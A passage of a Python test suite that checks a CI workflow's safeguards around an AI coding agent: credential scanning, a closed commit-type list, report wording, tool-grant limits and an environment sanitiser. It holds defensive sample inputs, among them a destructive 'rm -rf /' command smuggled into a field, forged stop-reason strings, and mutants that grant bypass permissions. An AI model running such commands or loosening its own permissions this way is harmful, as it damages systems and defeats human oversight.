                    result, output, _ = self.run_tree(job, tmp, **kwargs)
                    self.assertNotEqual(result.returncode, 0)
                    self.assertTrue(output.startswith("problem=" + expected), output)
                    self.assertNotIn(KEY, output + result.stdout + result.stderr)

    def test_a_finished_run_still_owes_its_body_and_its_red_run(self):
        """The allow case's other half: a model step that finished is held to
        both, as ever."""
        for job in self.JOBS:
            def red(t):
                (t / ".agent/red-run.txt").write_text("$ make test\nexit 1\n")
                (t / ".agent/red-run-12.txt").write_text("$ make test\nexit 1\n")

            with self.subTest(job=job, missing="body"), tempfile.TemporaryDirectory() as tmp:
                result, output, _ = self.run_tree(job, tmp, outcome="success", extra=red)
                self.assertNotEqual(result.returncode, 0)
                self.assertEqual(output, "problem=the agent wrote no non-empty .agent/pr-body.md\n")
            with self.subTest(job=job, missing="red"), tempfile.TemporaryDirectory() as tmp:
                result, output, _ = self.run_tree(job, tmp, outcome="success", body=True)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn("RED run", output)
            with self.subTest(job=job, missing="nothing"), tempfile.TemporaryDirectory() as tmp:
                result, _, t = self.run_tree(job, tmp, outcome="success", body=True, extra=red)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn("half a feature", (t / ".agent/agent.patch").read_text())

    def test_an_outcome_neither_finished_nor_failed_is_refused(self):
        """A cancelled run never reaches Collect, which keeps the implicit
        success(); were one to, or an outcome be lost, nothing is collected."""
        for job in self.JOBS:
            for outcome in ("cancelled", "skipped", "", "Success", "success\n"):
                with self.subTest(job=job, outcome=outcome), tempfile.TemporaryDirectory() as tmp:
                    result, output, t = self.run_tree(job, tmp, outcome=outcome, body=True)
                    self.assertNotEqual(result.returncode, 0)
                    self.assertEqual(output, "problem=the model step neither finished nor failed, "
                                             "so nothing is collected\n")
                    self.assertFalse((t / ".agent/agent.patch").exists())


class PublishTripwire(GitFixtures, Checker):
    """publish's authoritative scan, on a fresh runner, before the push."""

    def tripwire(self, workflow):
        return named(workflow, "publish", "Refuse a credential shape in .agent/ and the verified diff")

    def test_publish_refuses_a_key_shape_and_never_prints_it(self):
        run = self.tripwire(BASE)["run"]
        for where in (None, "prose", "body", "composed", "no-composed", "red", "patch", "binary", "alphabet"):
            with self.subTest(where=where), tempfile.TemporaryDirectory() as tmp:
                env = self.git_fixture(tmp)
                t = Path(tmp)
                env["RUNNER_TEMP"] = str(t / "rt")
                (t / "rt").mkdir()
                (t / ".agent").mkdir()
                (t / ".agent/pr-body.md").write_text("body\n" + (KEY if where == "body" else ""))
                # The body the pull request opens with: absent, the scan
                # cannot vouch for it and refuses.
                if where != "no-composed":
                    (t / ".agent-pr").mkdir()
                    (t / ".agent-pr/pr-body.md").write_text("body\n" + (KEY if where == "composed" else ""))
                if where == "prose":
                    (t / "src.txt").write_text(PROSE)
                if where == "red":
                    (t / ".agent/red-run.txt").write_text(KEY)
                if where == "patch":
                    (t / "src.txt").write_text(KEY)
                if where == "alphabet":
                    (t / "src.txt").write_text("token = " + ALPHABET_KEY + "\n")
                if where == "binary":
                    (t / "blob.bin").write_bytes(b"\0\1" + KEY.encode())
                idx = dict(env, GIT_INDEX_FILE=str(t / "rt/agent.idx"))
                subprocess.run(["git", "read-tree", "HEAD"], cwd=tmp, env=idx, check=True)
                for f in ("src.txt", "blob.bin"):
                    if (t / f).exists():
                        subprocess.run(["git", "add", f], cwd=tmp, env=idx, check=True)
                result = run_bash(run, tmp, env)
                if where in (None, "prose"):
                    self.assertEqual(result.returncode, 0, result.stderr)
                else:
                    self.assertNotEqual(result.returncode, 0)
                    self.assertIn("credential shape", result.stderr)
                self.assertNotIn(KEY, result.stdout + result.stderr)

    def test_publish_tripwire_removed_or_weakened_is_rejected(self):
        def removed(w):
            job_steps(w, "publish").remove(self.tripwire(w))

        def ignorable(w):
            self.tripwire(w)["continue-on-error"] = True

        def binary_only(w):
            st = self.tripwire(w)
            st["run"] = st["run"].replace("-p --text --no-renames", "--binary --no-renames")

        def fail_open(w):
            st = self.tripwire(w)
            st["run"] = st["run"].replace('if [ "$status" -ne 1 ]', 'if [ "$status" -eq 0 ]', 1)

        def other_grep(w):
            self.tripwire(w)["run"] += 'grep -aEq -- "$shape" .agent/pr-body.md\n'

        def composed_unscanned(w):
            st = self.tripwire(w)
            st["run"] = st["run"].replace('"$shape" .agent .agent-pr', '"$shape" .agent')

        def composed_after_the_tripwire(w):
            steps = job_steps(w, "publish")
            for st in [s for s in steps if (s.get("with") or {}).get("path") == ".agent-pr"]:
                steps.remove(st)
                steps.insert(steps.index(self.tripwire(w)) + 1, st)

        def after_push(w):
            st = job_steps(w, "publish")
            trip = self.tripwire(w)
            st.remove(trip)
            st.insert(st.index(named(w, "publish", "Push the verified commit to a literal agent ref")) + 1, trip)

        self.cases(((removed, "scans what it would publish for a key shape"),
                    (ignorable, "tripwire in `publish` is unconditional"),
                    (binary_only, "scans .agent/ and the verified diff as text"),
                    (fail_open, "refuses on a match or an error"),
                    (other_grep, "runs grep only as the key-shape tripwire"),
                    (composed_unscanned, "runs grep only as the key-shape tripwire"),
                    (composed_after_the_tripwire, "publish downloads the composed body before the tripwire"),
                    (after_push, "after the boundary and before the push")))

    def commit_type_block(self):
        build = step(BASE, "publish", "build")["run"]
        return build[build.index("type=feat"):build.index("\n{\n", build.index("type=feat"))]

    def run_commit_type_block(self, tmp, content):
        t = Path(tmp)
        (t / ".agent").mkdir()
        if content is not None:
            (t / ".agent/commit-type").write_bytes(content.encode())
        output = t / "output"
        result = subprocess.run(["bash", "-e", "-c", self.commit_type_block() + '\nprintf %s "$type"\n'],
                                cwd=tmp, env={"PATH": os.defpath, "GITHUB_OUTPUT": str(output)},
                                capture_output=True, text=True, timeout=10)
        return result, output.read_text() if output.exists() else ""

    def test_publish_reads_the_commit_type_from_a_closed_list(self):
        # A NUL byte is dropped by bash on `$(< file)`, so `f<NUL>ix` is `fix`:
        # still an allowed word, which is why the drop is harmless.
        cases = [(None, "feat"), ("f\0ix\n", "fix")] + [(t + "\n", t) for t in self.TYPES] \
            + [("feat; rm -rf /\n", None), ("feat\nfix\n", None), ("chore x\n", None),
               ("build\n", None), (" feat\n", None), ("FEAT\n", None), ("", None)]
        for content, expected in cases:
            with self.subTest(content=content), tempfile.TemporaryDirectory() as tmp:
                result, output = self.run_commit_type_block(tmp, content)
                if expected is None:
                    self.assertNotEqual(result.returncode, 0)
                    self.assertEqual((result.stdout, result.stderr), ("", self.TYPE_REFUSAL))
                    self.assertEqual(output, "problem=" + self.TYPE_PROBLEM + "\n")
                else:
                    self.assertEqual((result.returncode, result.stdout), (0, expected), result.stderr)
                    self.assertEqual(output, "")

    def test_commit_type_mutants_are_rejected(self):
        def any_type(wf):
            st = step(wf, "publish", "build")
            st["run"] = st["run"].replace('[ "$raw" = ci ]; then', '[ "$raw" = ci ] || true; then')

        def echoed(wf):
            st = step(wf, "publish", "build")
            st["run"] = st["run"].replace('nothing is published" >&2', 'nothing is published: $raw" >&2')

        def no_problem(wf):
            wf["jobs"]["publish"]["outputs"]["problem"] = "${{ steps.cap.outputs.problem }}"

        self.cases(((any_type, "exact allowlisted block"), (echoed, "exact allowlisted block"),
                    (no_problem, "carries the cap's refusal and the commit type's")))

    def test_a_retired_change_class_anywhere_in_github_is_rejected(self):
        leftover = ROOT / ".github" / "retired-class-probe.txt"
        leftover.write_text("agent:" + "refactor\n")
        try:
            self.assert_fails_with(BASE, "names a retired change class")
        finally:
            leftover.unlink()


class Report(Checker):
    """The real report step, with a fake gh."""

    def run_report(self, **env_values):
        report = BASE["jobs"]["report"]["steps"][0]
        with tempfile.TemporaryDirectory() as tmp:
            calls = Path(tmp) / "calls"
            env = {"PATH": os.defpath, "GH_CALLS": str(calls), "ISSUE_NUMBER": "7",
                   "RUN_URL": "https://example.invalid/run", "CONTRACT_PROBLEM": "",
                   "COLLECT_PROBLEM": "", "PUBLISH_PROBLEM": "", "PR_URL": "", "PICK_PROBLEM": "",
                   "RESERVE": "", "FALLBACK": "", "RUNTIME": "claude", "MODEL": "", "EPIC": "false",
                   "LOTS": "", "MODEL_OUTCOME": "success", "STOP_REASON": "", "CHECKS_RESULT": "success",
                   **env_values}
            result = run_bash(report["run"], tmp, env, prefix=FAKE_GH)
            self.assertEqual(result.returncode, 0, result.stderr)
            return calls.read_text().replace("\0", " ")

    def test_report_names_a_contract_refusal_and_spends_nothing(self):
        calls = self.run_report(CONTRACT_PROBLEM="the issue has no `## Tests to land` section")
        self.assertIn("Not implemented: the issue has no `## Tests to land` section. This is checked "
                      "before the model is invoked, so no model time was spent.", calls)
        self.assertIn("--remove-label agent:go", calls)

    def test_report_names_the_pick_refusal_without_claiming_a_probe(self):
        for problem in ("no usable subscription token: slot 1 exhausted (429)",
                        "no usable subscription token: slot 1 malformed (not sent)"):
            with self.subTest(problem=problem):
                calls = self.run_report(PICK_PROBLEM=problem)
                self.assertIn("Not implemented: " + problem + ".", calls)
                self.assertIn("No subscription token could be used", calls)
                said = calls.replace(problem, "")
                self.assertNotIn("probe", said)
                self.assertNotIn("no model time was spent", calls)
                self.assertIn("--remove-label agent:go", calls)

    def test_report_names_collects_and_publishs_refusals_apart(self):
        calls = self.run_report(COLLECT_PROBLEM="the agent produced no change")
        self.assertIn("Not implemented: the agent produced no change. The model had already run", calls)
        self.assertIn("nothing was published", calls)
        calls = self.run_report(PUBLISH_PROBLEM="2 agent pull requests are already open")
        self.assertIn("spent model time and produced nothing", calls)

    def test_report_flags_a_reserve_or_fallback_token(self):
        calls = self.run_report(PR_URL="https://example.invalid/pr/1", RESERVE="true")
        self.assertIn("Implemented: https://example.invalid/pr/1", calls)
        self.assertIn("already in its reserve — see the run summary: https://example.invalid/run", calls)
        # The threshold lives in the picker; a number here is a second copy.
        self.assertNotIn("80", calls)
        calls = self.run_report(PR_URL="https://example.invalid/pr/1", FALLBACK="true")
        self.assertIn("picked unprobed", calls)
        calls = self.run_report(FALLBACK="true")
        self.assertIn("The agent run failed. Log: https://example.invalid/run", calls)
        self.assertIn("picked unprobed", calls)
        self.assertIn("--remove-label agent:go", calls)

    def test_report_on_an_ordinary_token_says_nothing_of_a_reserve(self):
        for extra in ({"PR_URL": "https://example.invalid/pr/1"}, {}):
            with self.subTest(**extra):
                calls = self.run_report(RESERVE="false", FALLBACK="false", **extra)
                self.assertNotIn("reserve", calls)
                self.assertNotIn("unprobed", calls)

    def test_report_says_which_implementer_ran(self):
        calls = self.run_report(PR_URL="https://pr", RUNTIME="openrouter", MODEL="openai/gpt-5.3-codex")
        self.assertIn("OpenCode 1.18.33 through OpenRouter, model `openai/gpt-5.3-codex`, and opened "
                      "as a draft", calls)
        calls = self.run_report(PR_URL="https://pr", EPIC="true", LOTS="12 13")
        self.assertIn("one per lot (12 13)", calls)

    def test_report_says_an_unfinished_run_did_not_finish_and_links_the_draft(self):
        calls = self.run_report(PR_URL="https://pr/7", MODEL_OUTCOME="failure", STOP_REASON="error_max_turns")
        self.assertIn("Not finished: the model step ended `failure`, result `error_max_turns`", calls)
        self.assertIn("salvaged as a draft, https://pr/7", calls)
        self.assertIn("nothing in it should be trusted as complete, and it closes nothing", calls)
        self.assertIn("close the draft first, then re-apply the label: the lane refuses an issue whose "
                      "agent pull request is still open", calls)
        self.assertNotIn("re-apply it to build again from the start", calls)
        self.assertIn("--remove-label agent:go", calls)
        self.assertNotIn("Implemented:", calls)
        # A stop reason read off a file the model's code could rewrite reaches
        # the issue only as a lowercase word.
        for forged in ("x`; Closes #5", "Error_max_turns", "error max", "error\nCloses #5"):
            with self.subTest(forged=forged):
                calls = self.run_report(PR_URL="https://pr/7", MODEL_OUTCOME="failure", STOP_REASON=forged)
                self.assertNotIn("Closes #5", calls)
                self.assertNotIn(forged, calls)
                self.assertIn("with no result recorded", calls)
        calls = self.run_report(COLLECT_PROBLEM="the agent produced no change", MODEL_OUTCOME="failure")
        self.assertIn("Not implemented: the agent produced no change.", calls)
        self.assertIn("The run did not finish: the model step ended `failure`", calls)

    def test_report_says_whether_the_checks_were_started(self):
        calls = self.run_report(PR_URL="https://pr/7")
        self.assertIn("Implemented: https://pr/7", calls)
        self.assertIn("Its checks were started on the pushed commit (gate.yml, by dispatch)", calls)
        self.assertNotIn("Approve workflows to run", calls)
        self.assertNotIn("--remove-label", calls)
        for result in ("failure", "skipped", "cancelled", ""):
            with self.subTest(result=result):
                calls = self.run_report(PR_URL="https://pr/7", CHECKS_RESULT=result)
                self.assertIn("Implemented: https://pr/7", calls)
                self.assertIn("could not be started by dispatch", calls)
                self.assertIn("Approve workflows to run", calls)

    def test_report_names_a_body_refusal_after_the_model(self):
        calls = self.run_report(PUBLISH_PROBLEM="the implementer wrote no pull request body, so none is composed")
        self.assertIn("Not implemented: the implementer wrote no pull request body, so none is composed. "
                      "The model had already run", calls)
        self.assertIn("--remove-label agent:go", calls)

    def test_report_mutants_are_rejected(self):
        def no_pick(wf):
            wf["jobs"]["report"]["if"] = wf["jobs"]["report"]["if"].replace(
                " || needs.route.outputs.pick_problem != ''", "")

        def folded(wf):
            env = wf["jobs"]["report"]["steps"][0]["env"]
            env["CONTRACT_PROBLEM"] = env["CONTRACT_PROBLEM"].replace(
                " }}", " || needs.agent.outputs.collect_problem }}")

        def no_lots(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["PUBLISH_PROBLEM"] = "${{ needs.publish.outputs.problem }}"

        def no_body(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["PUBLISH_PROBLEM"] = \
                "${{ needs.lots.outputs.problem || needs.publish.outputs.problem }}"

        def outcome_from_conclusion(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["MODEL_OUTCOME"] = "${{ needs.agent.result }}"

        def checks_assumed(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["CHECKS_RESULT"] = "success"

        def unreduced(wf):
            st = wf["jobs"]["report"]["steps"][0]
            st["run"] = st["run"].replace('*[!abcdefghijklmnopqrstuvwxyz_]*) STOP_REASON="" ;;', "x) ;;")

        def deaf_to_checks(wf):
            wf["jobs"]["report"]["needs"] = [n for n in wf["jobs"]["report"]["needs"] if n != "checks"]

        def no_fallback(wf):
            del wf["jobs"]["report"]["steps"][0]["env"]["FALLBACK"]

        def checkout(wf):
            wf["jobs"]["report"]["steps"].insert(0, {"uses": BASE["jobs"]["agent"]["steps"][0]["uses"]})

        self.cases(((no_pick, "a pick refusal included"),
                    (folded, "report reads CONTRACT_PROBLEM from exactly"),
                    (no_lots, "report reads PUBLISH_PROBLEM from exactly"),
                    (no_body, "report reads PUBLISH_PROBLEM from exactly"),
                    (outcome_from_conclusion, "report reads MODEL_OUTCOME from exactly"),
                    (checks_assumed, "report reads CHECKS_RESULT from exactly"),
                    (unreduced, "report reduces the stop reason to a lowercase word"),
                    (deaf_to_checks, "job `report` hears route, every implementer"),
                    (no_fallback, "report reads FALLBACK from exactly"),
                    (checkout, "job `report` runs no action")))


class Pick(Checker):
    """The token pick: once, in route, by the tested script."""

    def test_the_pick_moved_weakened_or_replaced_is_rejected(self):
        def ignorable(wf):
            step(wf, "route", "pick")["continue-on-error"] = True

        def missing(wf):
            wf["jobs"]["route"]["steps"] = [s for s in job_steps(wf, "route") if s.get("id") != "pick"]

        def inline(wf):
            step(wf, "route", "pick")["run"] = "bash .github/agent-gate-ready"

        def wrong_slot(wf):
            step(wf, "route", "pick")["env"]["SLOT2_TOKEN"] = "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN_3 }}"

        def extra_secret(wf):
            step(wf, "route", "pick")["env"]["ROUTER_KEY"] = "${{ secrets.OPENROUTER_API_KEY }}"

        def key_path(wf):
            step(wf, "route", "pick")["if"] = "steps.configured.outputs.ready == 'true'"

        self.cases(((ignorable, "a refusal stops route"), (missing, "in that order"),
                    (inline, "picked by the tested script"), (wrong_slot, "each from its own secret"),
                    (extra_secret, "token slots in its pick step"), (key_path, "never on the key path")))

    def test_model_pin_drift_is_rejected(self):
        def drop_model_arg(wf):
            claude_step(wf, "agent")["with"]["claude_args"] = "--max-turns 80"

        def second_model_arg(wf):
            claude_step(wf, "review")["with"]["claude_args"] += " --model claude-haiku-4-5"

        def literal_model(wf):
            st = claude_step(wf, "agent-epic")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                "--model ${{ env.AGENT_MODEL }}", "--model claude-opus-5-5")

        def drop_route_model(wf):
            del wf["jobs"]["route"]["env"]["AGENT_MODEL"]

        def review_other_model(wf):
            wf["jobs"]["review"]["env"]["AGENT_MODEL"] = "claude-haiku-4-5"

        def epic_subagent_model(wf):
            st = claude_step(wf, "agent-epic")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                '"model":"claude-opus-5-5","maxTurns":80', '"model":"claude-sonnet-5","maxTurns":80')

        self.cases(((drop_model_arg, "the model runs on"), (second_model_arg, "the model runs on"),
                    (literal_model, "the model runs on"), (drop_route_model, "route pins AGENT_MODEL"),
                    (review_other_model, "runs the model route probes"),
                    (epic_subagent_model, "sub-agent `lot-builder` has exactly its keys")))

    def test_warmup_mutants_are_rejected(self):
        def job(wf):
            return wf["jobs"]["warmup"]

        def run_step(wf):
            return next(s for s in job(wf)["steps"] if "run" in s)

        def checkout(wf):
            return next(s for s in job(wf)["steps"] if "uses" in s)

        def add_trigger(wf):
            wf[True if True in wf else "on"]["push"] = None

        def add_model(wf):
            job(wf)["steps"].append({"uses": "anthropics/claude-code-action@"
                                     "756cc22e19660d20e8cc9496b4f242475a7f7790"})

        def grant_write(wf):
            job(wf)["permissions"]["contents"] = "write"

        def second_job(wf):
            wf["jobs"]["other"] = {"runs-on": "ubuntu-latest", "timeout-minutes": 1, "steps": [{"run": "true"}]}

        def choose_instead(wf):
            run_step(wf)["run"] = "bash .github/agent-pick-token"

        def extra_run(wf):
            job(wf)["steps"].append({"run": "curl https://example.invalid"})

        def persist(wf):
            del checkout(wf)["with"]["persist-credentials"]

        def other_sha(wf):
            checkout(wf)["uses"] = "actions/checkout@" + "0" * 40

        def arbitrary_secret(wf):
            run_step(wf)["env"]["SLOT1_TOKEN"] = "${{ secrets.AGENT_PAT }}"

        def swapped_slot(wf):
            run_step(wf)["env"]["SLOT4_TOKEN"] = "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN }}"

        def no_timeout(wf):
            del job(wf)["timeout-minutes"]

        def top_permissions(wf):
            wf["permissions"] = {"contents": "read"}

        def other_model(wf):
            job(wf)["env"]["AGENT_MODEL"] = "claude-haiku-4-5"

        cases = ((add_trigger, "`schedule` and `workflow_dispatch` only"),
                 (add_model, "never invokes the model action"),
                 (grant_write, "holds exactly contents: read, and no write permission"),
                 (second_job, "exactly one job"),
                 (choose_instead, "runs exactly `bash .github/agent-pick-token --probe-only`"),
                 (extra_run, "and nothing else"),
                 (persist, "persist-credentials: false"),
                 (other_sha, "pinned to the SHA agent-implement.yml uses"),
                 (arbitrary_secret, "not an arbitrary one"),
                 (swapped_slot, "each from its own secret"),
                 (no_timeout, "every job declares a timeout"),
                 (top_permissions, "agent-warmup.yml declares `permissions: {}`"),
                 (other_model, "probes the model the lane runs"))
        for mutate, expect in cases:
            with self.subTest(mutation=mutate.__name__):
                warm = copy.deepcopy(WARM)
                mutate(warm)
                self.assert_fails_with(BASE, expect, warmup=warm)


class GrantRegressions(Checker):
    """The model's grant, the scrub that would cancel it, and the flags."""

    def with_args(self, job, args):
        return mutated(lambda wf: claude_step(wf, job)["with"].__setitem__("claude_args", args))

    def test_claude_args_mutants_are_rejected(self):
        base = claude_step(BASE, "agent")["with"]["claude_args"]
        for args, expect in ((base.replace("--permission-mode acceptEdits", ""), "permission mode"),
                             (base + " --permission-mode bypassPermissions", "permission mode is acceptEdits"),
                             (base + " --permission-mode bypassPermissions", "never given --permission-mode"),
                             (base + " --permission-mode=default", "permission mode is acceptEdits"),
                             (base + ' --allowedTools "Write"', "grants a write tool"),
                             (base + " --allowed-tools edit", "grants a write tool"),
                             (base + " --fallback-model x", "passes no `--fallback-model`"),
                             (base.replace("--max-turns 80", "--max-turns 400"), "`--max-turns` in `agent` is 80"),
                             (base + " --allowedTools Bash", "not on the exact list"),
                             (base + ' --allowedTools "Bash(*)"', "not on the exact list"),
                             (base + ' --allowedTools "Bash(:*)"', "not on the exact list"),
                             (base + " --allowedTools=WebFetch", "not on the exact list"),
                             (base + ' --allowedTools "mcp__x__y"', "not on the exact list"),
                             (base + " --add-dir /home/runner/work/_temp", "passes only"),
                             (base + " --add-dir=/tmp", "passes only"),
                             (base + " --settings '{\"permissions\":{}}'", "passes only"),
                             (base + " --mcp-config x.json", "passes only"),
                             (base + " --append-system-prompt hi", "passes only"),
                             (base + " --disallowedTools Write", "passes only"),
                             (base + " --model x#y --add-dir /", "carries no `#`"),
                             (base + " ${{ vars.EXTRA }}", "no expression but")):
            with self.subTest(args=args[-40:], expect=expect):
                self.assert_fails_with(self.with_args("agent", args), expect)

    def test_equals_spelling_of_accept_edits_remains_allowed(self):
        base = claude_step(BASE, "agent")["with"]["claude_args"]
        self.assertIn("--permission-mode acceptEdits", base)
        self.assert_allowed(self.with_args("agent", base.replace("--permission-mode acceptEdits",
                                                                 "--permission-mode=acceptEdits")))

    def test_settings_and_input_mutants_are_rejected(self):
        def fence_off(job):
            def mutate(wf):
                claude_step(wf, job)["with"]["settings"] = \
                    '{"permissions":{"blockReadsOutsideWorkingDirectories":false}}'
            mutate.__name__ = "fence off in " + job
            return mutate

        def no_settings(wf):
            del claude_step(wf, "agent")["with"]["settings"]

        def allow_write(wf):
            claude_step(wf, "agent")["with"]["settings"] = json.dumps(
                {"permissions": {"blockReadsOutsideWorkingDirectories": True, "allow": ["Write"]}})

        def extra_input(key):
            def mutate(wf):
                claude_step(wf, "agent")["with"][key] = "x"
            mutate.__name__ = key
            return mutate

        self.cases([(fence_off("agent"), "inline settings in `agent` are exactly"),
                    (fence_off("review"), "inline settings in `review` are exactly"),
                    (fence_off("agent-epic"), "inline settings in `agent-epic` are exactly"),
                    (no_settings, "takes exactly its inputs"),
                    (allow_write, "inline settings in `agent` are exactly")]
                   + [(extra_input(k), "takes exactly its inputs")
                      for k in ("plugins", "plugin_marketplaces", "path_to_claude_code_executable",
                                "show_full_output", "additional_permissions")])

    def test_anthropic_model_or_an_enabled_scrub_is_rejected_wherever_it_is_set(self):
        def model_env(wf):
            wf["jobs"]["agent"]["env"]["ANTHROPIC_MODEL"] = "claude-haiku-4-5"

        def step_env(wf):
            claude_step(wf, "agent").setdefault("env", {})["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "1"

        def workflow_env(wf):
            wf.setdefault("env", {})["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "true"

        def non_write_users(wf):
            claude_step(wf, "review")["with"]["allowed_non_write_users"] = "0"

        def inline_settings(wf):
            st = claude_step(wf, "agent-epic")
            settings = json.loads(st["with"]["settings"])
            settings["env"]["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "1"
            st["with"]["settings"] = json.dumps(settings)

        self.cases(((model_env, "sets no ANTHROPIC_MODEL"),
                    (step_env, "leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off"),
                    (workflow_env, "leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off"),
                    (non_write_users, "turns the scrub on"),
                    (inline_settings, "inline settings env in `agent-epic` leaves")))

    def test_checked_in_settings_enabling_the_scrub_is_rejected(self):
        settings = json.loads(SETTINGS.read_text())
        settings["env"] = {"CLAUDE_CODE_SUBPROCESS_ENV_SCRUB": "1"}
        self.assert_fails_with(copy.deepcopy(BASE),
                               ".claude/settings.json env leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off",
                               settings=settings)

    def test_explicit_scrub_opt_out_remains_allowed(self):
        self.assert_allowed(mutated(lambda wf: claude_step(wf, "agent").setdefault("env", {}).__setitem__(
            "CLAUDE_CODE_SUBPROCESS_ENV_SCRUB", "0")))


def grant_tests(wf, entry, flag="true"):
    """Add a test command to agent's and the epic's grant together, and set the
    flag on both jobs and route's mirrors — the whole of what a project does."""
    for job in ("agent", "agent-epic"):
        st = claude_step(wf, job)
        st["with"]["claude_args"] = st["with"]["claude_args"].replace(
            '--allowedTools "Read,Glob,Grep', '--allowedTools "Read,Glob,Grep,' + entry, 1)
    for job, suffix in (("agent", "AGENT"), ("agent-epic", "EPIC")):
        wf["jobs"][job]["env"]["AGENT_CAN_RUN_TESTS"] = flag
        wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_" + suffix] = flag


class TestGrantAgreement(Checker):
    """Each implementer's AGENT_CAN_RUN_TESTS says what its grant says: route
    refuses a `## Reproduction` issue on the flag, before any spend."""

    def test_a_scoped_test_command_granted_and_flagged_remains_allowed(self):
        self.assert_allowed(mutated(lambda wf: grant_tests(wf, "Bash(npm test:*)")))

    def test_flag_and_grant_disagreeing_is_rejected(self):
        def granted_unflagged(wf):
            grant_tests(wf, "Bash(npm test:*)", flag="false")

        def flagged_ungranted(wf):
            wf["jobs"]["agent"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_AGENT"] = "true"

        def epic_flagged_ungranted(wf):
            wf["jobs"]["agent-epic"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_EPIC"] = "true"

        def lane_tools_are_not_tests(wf):
            wf["jobs"]["agent-epic"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_EPIC"] = "true"

        def opencode_flagged_ungranted(wf):
            wf["jobs"]["agent-opencode"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_OPENCODE"] = "true"

        self.cases(((granted_unflagged, "on `agent` is 'true' exactly when"),
                    (granted_unflagged, "on `agent-epic` is 'true' exactly when"),
                    (flagged_ungranted, "on `agent` is 'true' exactly when"),
                    (epic_flagged_ungranted, "on `agent-epic` is 'true' exactly when"),
                    (lane_tools_are_not_tests, "on `agent-epic` is 'true' exactly when"),
                    (opencode_flagged_ungranted, "agent-opencode's AGENT_CAN_RUN_TESTS is 'true' exactly")))

    def test_a_test_grant_on_one_claude_implementer_only_is_rejected(self):
        def agent_only(wf):
            st = claude_step(wf, "agent")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                '"Read,Glob,Grep"', '"Read,Glob,Grep,Bash(npm test:*)"')
            wf["jobs"]["agent"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_AGENT"] = "true"
        self.assert_fails_with(mutated(agent_only), "exactly agent's grant plus the lot tools")


class EnvSanitiser(Checker):
    """A granted test command runs model-edited code, which can write GITHUB_ENV
    and GITHUB_PATH for every later step of the job."""

    def test_sanitiser_removed_moved_or_weakened_is_rejected(self):
        def removed(job):
            def mutate(wf):
                job_steps(wf, job).remove(step(wf, job, "sanitize"))
            mutate.__name__ = "removed from " + job
            return mutate

        def after_collect(job):
            def mutate(wf):
                st = job_steps(wf, job)
                s = step(wf, job, "sanitize")
                st.remove(s)
                st.insert(st.index(collect(wf, job)) + 1, s)
            mutate.__name__ = "after collect in " + job
            return mutate

        def edit(job, key, value):
            def mutate(wf):
                step(wf, job, "sanitize")[key] = value
            mutate.__name__ = "%s %s in %s" % (key, value, job)
            return mutate

        def less(wf):
            s = step(wf, "agent-epic", "sanitize")
            s["run"] = s["run"].replace('  echo "BASH_ENV="\n', "")

        cases = []
        for job in ("agent", "agent-opencode", "agent-epic"):
            cases += [(removed(job), "the env sanitiser exists once in `%s`" % job),
                      (after_collect(job), "immediately after the model step"),
                      (edit(job, "continue-on-error", True), "cannot be ignored"),
                      (edit(job, "if", "always()"), "cannot be ignored"),
                      (edit(job, "run", "bash .github/sanitize"), "runs exactly its pinned inline text")]
        cases += [(less, "runs exactly its pinned inline text"),
                  (edit("agent", "shell", "/tmp/x {0}"), "uses a shell this suite can read")]
        self.cases(cases)

    def test_sanitiser_clears_the_loader_variables_and_prepends_system_bins(self):
        sanitize = step(BASE, "agent", "sanitize")
        with tempfile.TemporaryDirectory() as tmp:
            env_file, path_file = Path(tmp) / "env", Path(tmp) / "path"
            proc = subprocess.run(["/bin/bash", "--noprofile", "--norc", "-e", "-o", "pipefail",
                                   "-c", sanitize["run"]],
                                  env={"GITHUB_ENV": str(env_file), "GITHUB_PATH": str(path_file)},
                                  capture_output=True, text=True, timeout=10)
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertEqual(path_file.read_text().split(), ["/usr/bin", "/bin"])
            for var in ("BASH_ENV", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES"):
                self.assertIn(var + "=\n", env_file.read_text())
            # The runner refuses NODE_OPTIONS from $GITHUB_ENV; it is cleared
            # in the step's own env instead.
            self.assertNotIn("NODE_OPTIONS", env_file.read_text())
            self.assertEqual(sanitize["env"]["NODE_OPTIONS"], "")


SECRET = "sk-ant-oat01-FIXTURE-SECRET-must-not-leak"


class Diagnostics(Checker):
    """agent-diagnose, from the copy set aside before the model, after every
    model run; never the raw execution file."""

    def test_diagnostics_wiring_mutants_are_rejected(self):
        def from_checkout(job):
            def mutate(wf):
                step(wf, job, "diagnose")["run"] = step(wf, job, "diagnose")["run"].replace(
                    '"$RUNNER_TEMP/agent-diagnose"', ".github/agent-diagnose", 1)
            mutate.__name__ = "from checkout in " + job
            return mutate

        def copy_after_model(wf):
            st = job_steps(wf, "agent")
            aside = step(wf, "agent", "aside")
            st.remove(aside)
            st.insert(st.index(claude_step(wf, "agent")) + 1, aside)

        def second_write(wf):
            step(wf, "review", "diagnose")["run"] = \
